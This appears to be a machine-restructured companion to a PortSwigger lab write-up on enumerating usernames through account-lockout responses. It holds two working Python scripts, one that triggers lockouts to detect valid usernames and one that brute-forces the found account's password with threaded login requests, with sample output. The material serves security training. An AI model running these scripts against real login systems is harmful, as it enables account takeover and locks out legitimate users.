# Username enumeration via account lock

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-862DF7E6B93A706A`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Authentication/Auth-7/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Authentication/Auth-7/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Username enumeration via account lock! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Username enumeration via account lock! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Username enumeration via account lock and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)

## Tools

python

## Phases

### exploitation: Exploitation

Login page: Let's try to login as an invalid user: It displays Invalid username or password.. Let's try to use a python script to login as different users 5 times: Found user: activestat Let's check that account is locked or not! Yep, it's locked. Now, we can confirm that user activestat is exist, and we also able to brute force this account. Found user activestat's password: <REDACTED_SECRET> Let's wait for a minute to let the account unlock and login as user activestat: We're user activestat!

```py
#!/usr/bin/env python3

import requests
from threading import Thread
from time import sleep

def fetchUsername(filename):
    listUsername = list()

    with open(filename) as fd:
        for line in fd:
            listUsername.append(line.strip())

    return listUsername

def sendRequest(url, cookie, username):
    loginData = {
        'username': username,
        'password': 'anything'
    }

    listLoginRequestText = list()

    listLoginRequestText.append(requests.post(url, cookies=cookie, data=loginData).text)
    listLoginRequestText.append(requests.post(url, cookies=cookie, data=loginData).text)
    listLoginRequestText.append(requests.post(url, cookies=cookie, data=loginData).text)
    listLoginRequestText.append(requests.post(url, cookies=cookie, data=loginData).text)
    listLoginRequestText.append(requests.post(url, cookies=cookie, data=loginData).text)

    for request in listLoginRequestText:
        if 'Invalid username or password.' not in request:
            print(f'[+] Found user: {username}')

def main():
    url = 'https://0a5800d40365f484c07836ae00550058.web-security-academy.net/login'
    cookie = {'session': 'X0W6GBckB490eopZRS9bX6cI2QsFWb1v'}

    userFileName = './auth_username.txt'
    listUsername = fetchUsername(userFileName)
    
    for username in listUsername:
        thread = Thread(target=sendRequest, args=(url, cookie, username))
        thread.start()
        sleep(0.2)

if __name__ == '__main__':
    main()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication]
└─# python3 enum_username_aclock.py 
[+] Found user: activestat
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication]
└─# python3 enum_password_aclock.py
[+] Found password: <REDACTED_SECRET>

### exploitation: Exploitation (command 2)

Login page: Let's try to login as an invalid user: It displays Invalid username or password.. Let's try to use a python script to login as different users 5 times: Found user: activestat Let's check that account is locked or not! Yep, it's locked. Now, we can confirm that user activestat is exist, and we also able to brute force this account. Found user activestat's password: <REDACTED_SECRET> Let's wait for a minute to let the account unlock and login as user activestat: We're user activestat!

```py
#!/usr/bin/env python3

import requests
from threading import Thread
from time import sleep

def fetchPassword(filename):
    listPassword = list()

    with open(filename) as fd:
        for line in fd:
            listPassword.append(line.strip())

    return listPassword

def sendRequest(url, cookie, password):
    loginData = {
        'username': 'activestat',
        'password': password
    }

    loginRequestText = requests.post(url, cookies=cookie, data=loginData).text

    if 'Invalid username or password.' not in loginRequestText and 'You have made too many incorrect login attempts. Please try again in 1 minute(s).' not in loginRequestText:
        print(f'[+] Found password: <REDACTED_SECRET>')

def main():
    url = 'https://0a5800d40365f484c07836ae00550058.web-security-academy.net/login'
    cookie = {'session': 'X0W6GBckB490eopZRS9bX6cI2QsFWb1v'}

    passwordFileName = './auth_password.txt'
    listPassword = fetchPassword(passwordFileName)
    
    for password in listPassword:
        thread = Thread(target=sendRequest, args=(url, cookie, password))
        thread.start()
        sleep(0.2)

if __name__ == '__main__':
    main()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication]
└─# python3 enum_username_aclock.py 
[+] Found user: activestat
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication]
└─# python3 enum_password_aclock.py
[+] Found password: <REDACTED_SECRET>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Authentication/Auth-7/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Authentication/Auth-7/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
